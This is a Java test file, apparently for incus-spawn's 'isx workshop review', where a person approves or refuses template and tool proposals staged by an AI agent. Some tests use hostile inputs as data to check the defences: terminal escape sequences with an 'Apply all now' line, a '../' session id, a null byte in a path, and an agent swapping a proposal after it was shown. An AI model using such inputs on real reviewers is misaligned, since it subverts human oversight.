        stageCreate("tpl-one", "name: tpl-one\nparent: tpl-minimal\n", "");
        stageCreate("tpl-two", "name: tpl-two\nparent: tpl-minimal\n", "");

        var run = run("05-pick", "p", "2, 7", "s");

        assertTrue(run.text().contains("Picked: tpl-two\n"), run.text());
        assertEquals(WorkshopReview.Outcome.SAVED, run.outcome());
        assertFalse(Files.exists(userImages.resolve("tpl-one.yaml")));
        assertTrue(Files.exists(userImages.resolve("tpl-two.yaml")));
        var left = store.loadRequired("s1").stagedEntries();
        assertEquals(List.of("tpl-one"), left.stream().map(e -> e.name()).toList());
    }

    @Test
    void aPickThatLeavesOutItsParentIsRefused() throws Exception {
        stageCreate("tpl-base", "name: tpl-base\nparent: tpl-minimal\n", "");
        stageCreate("tpl-child", "name: tpl-child\nparent: tpl-base\n", "");

        // The parent is shown first, so 2 is the child alone
        var run = run("06-pick-refused", "p", "2", "n", "");

        assertTrue(run.text().contains("tpl-child is built on tpl-base, which is staged but not picked."), run.text());
        assertTrue(run.text().contains("Pick tpl-base too? (Y/n): n"), run.text());
        assertTrue(run.text().contains("Nothing was written: tpl-child needs tpl-base."), run.text());
        assertFalse(Files.exists(userImages.resolve("tpl-child.yaml")));
        assertEquals(2, store.loadRequired("s1").stagedEntries().size());
    }

    static final String RIPGREP = """
            name: ripgrep
            description: ripgrep
            packages: [ripgrep]
            """;

    /** #3479: a picked template whose staged tool was left out is offered it, and Enter picks it too. */
    @Test
    void aPickedTemplateIsOfferedTheStagedToolItUses() throws Exception {
        stageTool("ripgrep", RIPGREP, "");
        stageCreate("tpl-rg", "name: tpl-rg\nparent: tpl-minimal\ntools:\n  - ripgrep\n", "");

        // The tool is shown first, so 2 is the template alone
        var run = run("06b-pick-adds-tool", "p", "2", "", "s");

        assertTrue(run.text().contains("tpl-rg uses the tool ripgrep, which is staged but not picked."), run.text());
        assertTrue(run.text().contains("Picked ripgrep too"), run.text());
        assertEquals(WorkshopReview.Outcome.SAVED, run.outcome());
        assertTrue(Files.exists(userImages.resolve("tpl-rg.yaml")));
        assertTrue(Files.exists(dev.incusspawn.tool.ToolDefLoader.userToolsDir().resolve("ripgrep.yaml")));
        assertFalse(run.text().contains("Templates do not list"), run.text());
        assertTrue(store.loadRequired("s1").stagedEntries().isEmpty());
    }

    /** #3479: declining the tool writes nothing, rather than a template isx build refuses. */
    @Test
    void aPickedTemplateWithoutItsStagedToolIsNeverWritten() throws Exception {
        stageTool("ripgrep", RIPGREP, "");
        stageCreate("tpl-rg", "name: tpl-rg\nparent: tpl-minimal\ntools:\n  - ripgrep\n", "");

        var run = run("06c-pick-declines-tool", "p", "2", "n", "");

        assertTrue(run.text().contains("Nothing was written: tpl-rg needs ripgrep."), run.text());
        assertFalse(Files.exists(userImages.resolve("tpl-rg.yaml")));
        assertEquals(2, store.loadRequired("s1").stagedEntries().size());
    }

    /**
     * A tool the agent stages after the session was shown, which a shown template needs, refuses an
     * apply of everything shown in words that fit it, and the session is shown again with it.
     */
    @Test
    void aToolStagedSinceTheSessionWasShownRefusesTheApplyAndIsShown() throws Exception {
        stageCreate("tpl-rg", "name: tpl-rg\nparent: tpl-minimal\ntools:\n  - ripgrep\n", "");
        Runnable stagesTheTool = () -> {
            try {
                stageTool("ripgrep", RIPGREP, "");
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        };

        var run = run("06e-tool-staged-since", ScriptedPrompts.lines("s", ""), Map.of(1, stagesTheTool), false, "s1");

        var text = WRAPPED.matcher(run.text()).replaceAll(" ");
        assertTrue(text.contains("tpl-rg uses the tool ripgrep, which the session now stages and this apply leaves out"), run.text());
        assertFalse(text.contains("staged but not picked"), run.text());
        assertTrue(text.contains("The session is shown again as it is now."), run.text());
        assertTrue(text.contains("NEW ripgrep"), run.text());
        assertFalse(Files.exists(userImages.resolve("tpl-rg.yaml")));
    }

    /** #3487: a tool written alone, which no template lists, is said to do nothing until one does. */
    @Test
    void aToolNoTemplateListsIsNamedAfterItIsWritten() throws Exception {
        stageTool("ripgrep", RIPGREP, "");

        var run = run("06d-tool-alone", "s");

        assertEquals(WorkshopReview.Outcome.SAVED, run.outcome());
        assertTrue(WRAPPED.matcher(run.text()).replaceAll(" ").contains(
                "Templates do not list ripgrep yet, so builds do not install it: add it under 'tools:' with 'isx templates edit <template>'."),
                run.text());
    }

    @Test
    void anEditInTheEditorIsCheckedAndShownAgainBeforeItIsApplied() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: draft\n", "");
        editor = file -> {
            try {
                Files.writeString(file, Files.readString(file).replace("description: draft", "description: edited by hand"));
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        };

        var run = run("07-edit", "e", "a");

        assertTrue(run.text().contains("Saved your edit of tpl-web"), run.text());
        var after = run.text().substring(run.text().indexOf("Saved your edit"));
        assertTrue(after.contains("│ description: edited by hand"), run.text());
        assertTrue(Files.readString(userImages.resolve("tpl-web.yaml")).contains("description: edited by hand"));
        try (var left = Files.list(store.sessionDir("s1"))) {
            assertEquals(List.of("manifest.json"), left.map(p -> p.getFileName().toString()).toList());
        }
    }

    @Test
    void aFileChangedOnTheHostSinceStagingIsRefusedAndNothingIsWritten() throws Exception {
        var file = userImages.resolve("tpl-api.yaml");
        Files.writeString(file, "name: tpl-api\nparent: tpl-minimal\n");
        stageEdit("tpl-api", "name: tpl-api\nparent: tpl-minimal\ndescription: staged\n", "");
        stageCreate("tpl-new", "name: tpl-new\nparent: tpl-minimal\n", "");
        Files.writeString(file, "name: tpl-api\nparent: tpl-minimal\ndescription: saved on the host\n");

        var run = run("08-conflict", "a", "");

        assertTrue(run.text().contains("a file or a proposal changed since it was shown"), run.text());
        assertTrue(run.text().contains("tpl-api: File was modified on host since staging"), run.text());
        assertTrue(Files.readString(file).contains("saved on the host"));
        assertFalse(Files.exists(userImages.resolve("tpl-new.yaml")));
        assertEquals(2, store.loadRequired("s1").stagedEntries().size());
        assertEquals(List.of(), builds);
    }

    @Test
    void aProposalTheAgentStagedAgainAfterItWasShownIsNotApplied() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: shown\n", "");
        Runnable restage = () -> {
            try {
                stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: swapped\n", "");
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        };

        var run = run("09-restaged", ScriptedPrompts.lines("a", ""), Map.of(1, restage), false, "s1");

        assertTrue(run.text().contains("tpl-web: The agent changed this proposal after it was shown"), run.text());
        assertFalse(Files.exists(userImages.resolve("tpl-web.yaml")));
        // Shown again as it is now
        assertTrue(run.text().contains("│ description: swapped"), run.text());
    }

    @Test
    void discardRemovesTheProposalsAndKeepsTheSession() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");

        var run = run("10-discard", "d", "y");

        assertEquals(WorkshopReview.Outcome.DISCARDED, run.outcome());
        var manifest = store.loadRequired("s1");
        assertTrue(manifest.stagedEntries().isEmpty());
        assertFalse(Files.exists(userImages.resolve("tpl-web.yaml")));
    }

    @Test
    void readRequestsComeFirstAndEachAnswerIsRecorded() throws Exception {
        request("tpl-one", "I need its packages");
        request("tpl-two", "");
        request("tpl-three", "");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");

        // Allow the first, deny the second, decide the third later, then leave the proposal staged
        var run = run("11-read-requests", "1", "3", "", "");

        var text = run.text();
        assertTrue(text.indexOf("Read request") < text.indexOf("NEW tpl-web"), text);
        assertTrue(text.contains("The agent says: I need its packages"), text);
        var manifest = store.loadRequired("s1");
        assertEquals(List.of("tpl-one"), manifest.readAllowlist().stream().map(a -> a.name()).toList());
        assertEquals(List.of("tpl-three"), manifest.pendingReadRequests().stream().map(r -> r.name()).toList());
        assertEquals(ReadTier.METADATA, manifest.readTier());
        // #3484: a grant says what happens next, once
        assertTrue(text.contains("The agent can read tpl-one now"), text);
        assertEquals(1, text.split("The agent goes on by itself", -1).length - 1, text);
    }

    @Test
    void allowingEveryFileRaisesTheTierAndAnswersEveryRequest() throws Exception {
        request("tpl-one", "");
        request("tpl-two", "");

        var run = run("12-read-all", "2");

        var manifest = store.loadRequired("s1");
        assertEquals(ReadTier.FULL, manifest.readTier());
        assertTrue(manifest.pendingReadRequests().isEmpty());
        // Only the request shown is recorded with its path; the tier covers tpl-two, never shown
        assertEquals(List.of("tpl-one"), manifest.readAllowlist().stream().map(a -> a.name()).toList());
        assertFalse(run.text().contains("tpl-two"), run.text());
        assertTrue(run.text().contains("The agent goes on by itself"), run.text());
        assertEquals(WorkshopReview.Outcome.LEFT, run.outcome());
    }

    /** #3482: an editor that did not start is named in words, with how to choose one, never as the exception. */
    @Test
    void anEditorThatIsNotInstalledIsNamedWithHowToChooseOne() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        editorFails = new IOException("Cannot run program \"isx-test-no-such-editor\": error=2, No such file or directory");

        var run = run("12b-no-editor", "e", "");

        var text = WRAPPED.matcher(run.text()).replaceAll(" ");
        assertTrue(text.contains("The editor did not start, so the proposal is unchanged."), run.text());
        assertTrue(text.contains("isx tried isx-test-no-such-editor, which is not installed."), run.text());
        // #3608: the open review cannot see a variable set later, so the advice names what works from here
        assertTrue(text.contains("Install it and press e again, or press Enter to leave the proposals staged"), run.text());
        assertTrue(run.text().contains("EDITOR=<editor> isx workshop review s1"), run.text());
        assertFalse(run.text().contains("Cannot run program"), run.text());
    }

    /** An installed editor that fails to start is not one to install, so only a new review can use another. */
    @Test
    void anInstalledEditorThatDoesNotStartIsNotOneToInstall() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        editorCommand = "sh";
        editorFails = new IOException("error=8, Exec format error");

        var run = run("12c-editor-fails", "e", "");

        assertTrue(run.text().contains("EDITOR=<editor> isx workshop review s1"), run.text());
        assertFalse(run.text().contains("Install it"), run.text());
    }

    @Test
    void textTheAgentWroteIsShownOnOneLineWithoutItsControls() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: \"a\u001b[2Jb\"\n",
                "Looks fine\n\u001b[31mApply all now\u0007");

        var run = run("13-guest-text", "");

        assertFalse(run.text().contains("\u001b"), run.text());
        assertFalse(run.text().contains("\u0007"), run.text());
        assertTrue(run.text().contains("The agent says: Looks fine [31mApply all now"), run.text());
    }

    @Test
    void withoutATerminalTheReviewIsShownAndNothingIsAsked() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");

        var run = run("14-no-terminal", null, Map.of(), false, "s1");

        assertEquals(WorkshopReview.Outcome.LEFT, run.outcome());
        assertTrue(run.text().contains("To apply or discard them, run this at a terminal:"), run.text());
        assertTrue(run.text().contains("isx workshop review s1"), run.text());
        assertFalse(Files.exists(userImages.resolve("tpl-web.yaml")));
    }

    @Test
    void nothingStagedAndAnUnknownSessionAreSaidSo() throws Exception {
        assertEquals(WorkshopReview.Outcome.LEFT, run("16-nothing").outcome());
        var unknown = run("17-unknown", ScriptedPrompts.lines(), Map.of(), false, "nope");
        assertEquals(WorkshopReview.Outcome.FAILED, unknown.outcome());
        assertTrue(unknown.text().contains("there is no workshop session named 'nope'."), unknown.text());
        assertEquals(WorkshopReview.Outcome.FAILED,
                run("18-invalid-id", ScriptedPrompts.lines(), Map.of(), false, "../s1").outcome());
    }

    @Test
    void aCallerThatHoldsAWorkshopIsOfferedTheWayBack() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");

        var run = run("19-return", ScriptedPrompts.lines("r"), Map.of(), true, "s1");

        assertEquals(WorkshopReview.Outcome.RETURN, run.outcome());
        assertTrue(run.text().contains("r  Return to the workshop"), run.text());
        assertEquals(1, store.loadRequired("s1").stagedEntries().size());
    }

    @Test
    void aFileWrittenInACheckoutPointsAtGit() throws Exception {
        // Under the home, shown from ~: a temp directory's path is as long as the platform makes it (macOS's
        // /var/folders/...), and a path is never broken across lines, so the frame would depend on it
        var checkout = dev.incusspawn.Environment.home().resolve("my-templates");
        Files.createDirectories(checkout.resolve("images"));
        Files.createDirectories(checkout.resolve(".git"));
        config.setSearchPaths(List.of(checkout.toString()));
        store.stageCreate("s1", DefinitionKind.TEMPLATE, "tpl-shared",
                policy().resolveCreate(DefinitionKind.TEMPLATE, "tpl-shared", checkout.resolve("images").toString(), live()),
                "name: tpl-shared\nparent: tpl-minimal\n", "");

        var run = run("20-checkout", "s");

        assertTrue(run.text().contains("in a checkout of your templates"), run.text());
        assertTrue(Files.exists(checkout.resolve("images/tpl-shared.yaml")));
        assertTrue(run.text().contains("File: ~/my-templates/images/tpl-shared.yaml"), run.text());
        var joined = WRAPPED.matcher(run.text()).replaceAll(" ");
        assertTrue(joined.contains("The changes in ~/my-templates are ready for 'git diff' and 'git commit'."), run.text());
    }

    @Test
    void anEditIsNotSavedOverAVersionTheAgentStagedWhileTheEditorWasOpen() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: shown\n", "");
        editor = file -> {
            try {
                stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: agent v2\n", "");
                Files.writeString(file, Files.readString(file).replace("shown", "by hand"));
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        };

        var run = run("24-edit-over-restage", "e", "");

        assertTrue(run.text().contains("your edit was not saved:\n      The agent changed this proposal after it was shown"), run.text());
        assertTrue(store.loadRequired("s1").stagedEntries().getFirst().candidateYaml().contains("agent v2"));
        // What the person typed is kept, outside the session
        var kept = store.stagingRoot().getParent().resolve("workshop-edits/s1-tpl-web.yaml");
        assertTrue(Files.readString(kept).contains("description: by hand"));
        assertTrue(WRAPPED.matcher(run.text()).replaceAll(" ").contains("Your text is kept in "), run.text());
    }

    @Test
    void aFailedBuildIsItsOwnOutcomeAndExitsNonZero() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        buildSucceeds = false;

        var run = run("25-build-failed", "a");

        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertEquals(1, WorkshopCommand.Review.exitCode(run.outcome()));
        assertTrue(Files.exists(userImages.resolve("tpl-web.yaml")));
        assertTrue(run.text().contains("The files are written. This builds them again:\n    isx build tpl-web\n"), run.text());
        assertEquals(0, WorkshopCommand.Review.exitCode(WorkshopReview.Outcome.APPLIED));
    }

    /** #3487: a declined "Rebuild?" is no failure, and leaves the old build, so the edit still needs its build. */
    @Test
    void aDeclinedRebuildIsStillToBeBuilt() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        rebuildDeclined = true;

        var run = run("25c-rebuild-declined", "a");

        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome());
        assertTrue(run.text().contains("Build it: isx build tpl-web"), run.text());
        assertTrue(run.text().contains("Then try it: isx branch web-1 --from tpl-web"), run.text());
    }

    /** #3487: isx build stops at a parent that is up to date, so the command to try again names those between too. */
    @Test
    void aFailedBuildNamesTheParentsBetweenTwoWrittenTemplates() throws Exception {
        Files.writeString(userImages.resolve("tpl-gp.yaml"), "name: tpl-gp\nparent: tpl-minimal\n");
        Files.writeString(userImages.resolve("tpl-p.yaml"), "name: tpl-p\nparent: tpl-gp\n");
        Files.writeString(userImages.resolve("tpl-q.yaml"), "name: tpl-q\nparent: tpl-p\n");
        stageEdit("tpl-gp", "name: tpl-gp\nparent: tpl-minimal\npackages: [git]\n", "");
        stageCreate("tpl-c", "name: tpl-c\nparent: tpl-q\n", "");
        buildSucceeds = false;

        var run = run("25d-build-failed-parents-between", "a");

        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertTrue(run.text().contains("This builds them again:\n    isx build tpl-gp tpl-p tpl-q tpl-c\n"), run.text());
    }

    /** #3607: the command to try again leaves out a template the failed run did build. */
    @Test
    void aPartlyFailedBuildNamesOnlyTheTemplatesLeftToBuild() throws Exception {
        stageCreate("tpl-acme", "name: tpl-acme\nparent: tpl-minimal\n", "");
        stageCreate("tpl-bad", "name: tpl-bad\nparent: tpl-minimal\n", "");
        buildsFailing = Set.of("tpl-bad");

        var run = run("25e-build-partly-failed", "a");

        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertTrue(run.text().contains("This builds them again:\n    isx build tpl-bad\n"), run.text());
    }

    /** #3607: a template built from a parent that still lacks the change is built again, after that parent. */
    @Test
    void aPartlyFailedBuildNamesATemplateBuiltFromAStaleParent() throws Exception {
        Files.writeString(userImages.resolve("tpl-gp.yaml"), "name: tpl-gp\nparent: tpl-minimal\n");
        Files.writeString(userImages.resolve("tpl-p.yaml"), "name: tpl-p\nparent: tpl-gp\n");
        stageEdit("tpl-gp", "name: tpl-gp\nparent: tpl-minimal\npackages: [git]\n", "");
        stageCreate("tpl-c", "name: tpl-c\nparent: tpl-p\n", "");
        stageCreate("tpl-bad", "name: tpl-bad\nparent: tpl-minimal\n", "");
        buildsFailing = Set.of("tpl-bad");

        var run = run("25f-build-partly-failed-stale-parent", "a");

        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertTrue(run.text().contains("This builds them again:\n    isx build tpl-p tpl-c tpl-bad\n"), run.text());
    }

    /** #3487: a tool written beside the template whose build failed is still named as one no build installs. */
    @Test
    void aFailedBuildStillNamesTheToolNoTemplateLists() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        stageTool("ripgrep", RIPGREP, "");
        buildSucceeds = false;

        var run = run("25b-build-failed-tool", "a");

        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertTrue(run.text().contains("Templates do not list ripgrep yet"), run.text());
    }

    @Test
    void aTemplateTheProjectHereAlsoDefinesIsWrittenButNotBuilt() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        var theirs = new ImageDef();
        theirs.setName("tpl-web");
        theirs.setSource(tmp.resolve("project/.incus-spawn/images/tpl-web.yaml").toString());
        project = Map.of("tpl-web", theirs);

        var run = run("29-shadowed-by-project", "a");

        assertTrue(Files.exists(userImages.resolve("tpl-web.yaml")));
        assertTrue(builds.isEmpty());
        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertTrue(WRAPPED.matcher(run.text()).replaceAll(" ")
                .contains("the project in this directory has its own template tpl-web,"), run.text());
    }

    /** #3487: the build command a save ends with would build the project's file here, so it says to go elsewhere. */
    @Test
    void aSavedTemplateTheProjectHereAlsoDefinesIsToBeBuiltElsewhere() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        var theirs = new ImageDef();
        theirs.setName("tpl-web");
        theirs.setSource(tmp.resolve("project/.incus-spawn/images/tpl-web.yaml").toString());
        project = Map.of("tpl-web", theirs);

        var run = run("29b-saved-shadowed-by-project", "s");

        assertTrue(WRAPPED.matcher(run.text()).replaceAll(" ").contains("The project in this directory has its own"
                + " template tpl-web, so run this build from another directory. Build it: isx build tpl-web"), run.text());
    }

    @Test
    void aParentOrToolTheProjectHereAlsoDefinesStopsTheBuild() throws Exception {
        Files.writeString(userImages.resolve("tpl-base.yaml"), "name: tpl-base\nparent: tpl-minimal\n");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-base\ntools:\n  - maven\n", "");
        var theirs = new ImageDef();
        theirs.setName("tpl-base");
        theirs.setParent("tpl-minimal");
        theirs.setSource(tmp.resolve("project/.incus-spawn/images/tpl-base.yaml").toString());
        project = Map.of("tpl-base", theirs);
        tools = Set.of("maven");

        var run = run("30-parent-shadowed-by-project", "a");

        assertTrue(Files.exists(userImages.resolve("tpl-web.yaml")));
        assertTrue(builds.isEmpty());
        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        var said = WRAPPED.matcher(run.text()).replaceAll(" ");
        assertTrue(said.contains("template tpl-base") && said.contains("tool maven"), run.text());
        assertFalse(said.contains("template tpl-web"), run.text());
    }

    /** The tools were loaded before the review wrote a new one, as when the workshop entered its instance. */
    @Test
    void aToolRequiredByAToolJustWrittenThatTheProjectDefinesStopsTheBuild() throws Exception {
        var shared = dev.incusspawn.RuntimeServices.toolDefLoader();
        shared.reload();
        var stamped = new dev.incusspawn.tool.ToolDef();
        stamped.setName("known-from-a-stamp");
        shared.addFallbacks(Map.of("known-from-a-stamp", stamped));
        stageTool("ripgrep", RIPGREP + "requires: [claude]\n", "");
        stageCreate("tpl-rg", "name: tpl-rg\nparent: tpl-minimal\ntools:\n  - ripgrep\n", "");
        tools = Set.of("claude");

        var run = run("31b-new-tool-requires-shadowed", "a");

        assertTrue(builds.isEmpty());
        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertTrue(WRAPPED.matcher(run.text()).replaceAll(" ").contains("its own tool claude"), run.text());
        // The TUI resolves tools in the shared loader meanwhile, those of built templates' stamps too
        assertNotNull(shared.find("known-from-a-stamp"));
    }

    @Test
    void aToolRequiredByAToolOfTheTemplateThatTheProjectDefinesStopsTheBuild() throws Exception {
        // headroom requires claude: a project's claude would be installed beside the approved headroom
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools:\n  - headroom\n", "");
        tools = Set.of("claude");

        var run = run("31-required-tool-shadowed", "a");

        assertTrue(builds.isEmpty());
        assertEquals(WorkshopReview.Outcome.BUILD_FAILED, run.outcome());
        assertTrue(WRAPPED.matcher(run.text()).replaceAll(" ").contains("has its own tool claude,"), run.text());
    }

    @Test
    void anApplyThatCannotReadTheSessionWritesNothing() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        // After the session was shown, its manifest becomes unreadable: the apply's read of it under
        // the session's lock fails with an IOException, before anything is written
        var manifest = store.sessionDir("s1").resolve("manifest.json");
        Runnable unreadable = () -> {
            try {
                Files.delete(manifest);
                Files.createDirectory(manifest);
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        };

        var run = run("26-apply-read-failed", ScriptedPrompts.lines("a"), Map.of(1, unreadable), false, "s1");

        assertTrue(run.text().contains("the files were not written:"), run.text());
        assertFalse(Files.exists(userImages.resolve("tpl-web.yaml")));
        assertTrue(builds.isEmpty());
        // Showing the session again reads it again, which fails as the command's error
        assertEquals(null, run.outcome());
        assertTrue(run.text().contains("⟪threw Failure⟫"), run.text());
    }

    @Test
    void anApplyRefusedBeforeWritingShowsTheSessionAgain() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        // After the session was shown, the templates directory becomes a link to a checkout that is not
        // there: the apply refuses the destination before anything is written
        Runnable dangling = () -> {
            try {
                Files.delete(userImages);
                Files.createSymbolicLink(userImages, tmp.resolve("dotfiles-not-cloned"));
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        };

        var run = run("27-apply-refused", ScriptedPrompts.lines("a", ""), Map.of(1, dangling), false, "s1");

        assertTrue(run.text().contains("the files were not written:"), run.text());
        assertEquals(WorkshopReview.Outcome.LEFT, run.outcome());
        assertFalse(Files.exists(tmp.resolve("dotfiles-not-cloned")));
        assertEquals(1, store.loadRequired("s1").stagedEntries().size());
        // The directory is named from ~, so the frame holds whatever the home's length (macOS's /var/folders/...)
        assertTrue(run.text().contains("not writable:\n      ~/.config/incus-spawn/images"), run.text());
        // Shown again, after the error
        var after = run.text().substring(run.text().indexOf("the files were not written:"));
        assertTrue(after.contains("NEW tpl-web"), run.text());
    }

    @Test
    void anEditWhoseFileIsGoneIsShownWholeAndCannotBeApplied() throws Exception {
        var api = userImages.resolve("tpl-api.yaml");
        Files.writeString(api, "name: tpl-api\nparent: tpl-minimal\n");
        stageEdit("tpl-api", "name: tpl-api\nparent: tpl-minimal\ndescription: API\n", "");
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\n", "");
        Files.delete(api);

        var run = run("28-edit-target-gone", "a", "");

        assertTrue(run.text().contains("The file it changes is gone from the host"), run.text());
        assertTrue(run.text().contains("the proposals did not pass the check:"), run.text());
        assertFalse(Files.exists(api));
        assertFalse(Files.exists(userImages.resolve("tpl-web.yaml")));
        assertEquals(WorkshopReview.Outcome.LEFT, run.outcome());
    }

    @Test
    void aReadRequestWhosePathIsNotAPathIsShownAsText() throws Exception {
        store.recordPendingRead("s1", new PendingReadRequest(DefinitionKind.TEMPLATE, "tpl-odd", "user",
                "a\u0000b", "", Instant.now()));

        var run = run("22-odd-read-path", "3");

        assertTrue(run.text().contains("File: a b"), run.text());
        assertTrue(store.loadRequired("s1").pendingReadRequests().isEmpty());
    }

    @Test
    void discardKeepsAProposalTheAgentStagedAgainAfterItWasShown() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: shown\n", "");
        stageCreate("tpl-api", "name: tpl-api\nparent: tpl-minimal\n", "");
        Runnable restage = () -> {
            try {
                stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ndescription: swapped\n", "");
            } catch (IOException e) {
                throw new java.io.UncheckedIOException(e);
            }
        };

        var run = run("23-discard-restaged", ScriptedPrompts.lines("d", "y"), Map.of(2, restage), false, "s1");

        assertEquals(List.of("tpl-web"), store.loadRequired("s1").stagedEntries().stream().map(e -> e.name()).toList());
        assertTrue(run.text().contains("The agent staged these again after they were shown, so they\n      stay: tpl-web"), run.text());
    }

    private void request(String name, String reason) throws IOException {
        store.recordPendingRead("s1", new PendingReadRequest(DefinitionKind.TEMPLATE, name, "user",
                userImages.resolve(name + ".yaml").toString(), reason, Instant.now()));
    }

    @Test
    void severalPicksParseAsTheirIndexes() {
        assertEquals(List.of(0, 2), WorkshopReview.several(" 3, 1 ,9,x", 3));
        assertEquals(List.of(0, 1, 2), WorkshopReview.several("all", 3));
        assertEquals(List.of(), WorkshopReview.several("", 3));
    }

    /** #3521: a template that holds an agent can look into its own failure; one without cannot. */
    @Test
    void aBuiltTemplateWithAnAgentNamesTheWorkshopThatRunsInIt() throws Exception {
        stageCreate("tpl-web", "name: tpl-web\nparent: tpl-minimal\ntools:\n  - claude\n", "");
        stageCreate("tpl-plain", "name: tpl-plain\nparent: tpl-minimal\n", "");

        var run = run("60-try-with-an-agent", "a");

        assertEquals(WorkshopReview.Outcome.APPLIED, run.outcome());
        assertTrue(run.text().contains("isx workshop tpl-web --from tpl-web"), run.text());
        assertFalse(run.text().contains("isx workshop tpl-plain"), run.text());
    }

    /** Only the launcher's review leaves the command out: {@code isx workshop review} ends with the failed build, and would offer nothing. */
    @Test
    void aBuildThatFailsNamesTheWorkshopUnlessTheLauncherOffersTheReport() {
        assertTrue(new WorkshopReview(store, null, true).namesWorkshop(), "isx workshop review of a kept workshop");
        assertFalse(new WorkshopReview(store, null, true, new WorkshopNextSteps()).namesWorkshop(), "the launcher's");
        assertTrue(new WorkshopReview(store, null, false, new WorkshopNextSteps()).namesWorkshop(), "the launcher's, its instance gone");
    }
}
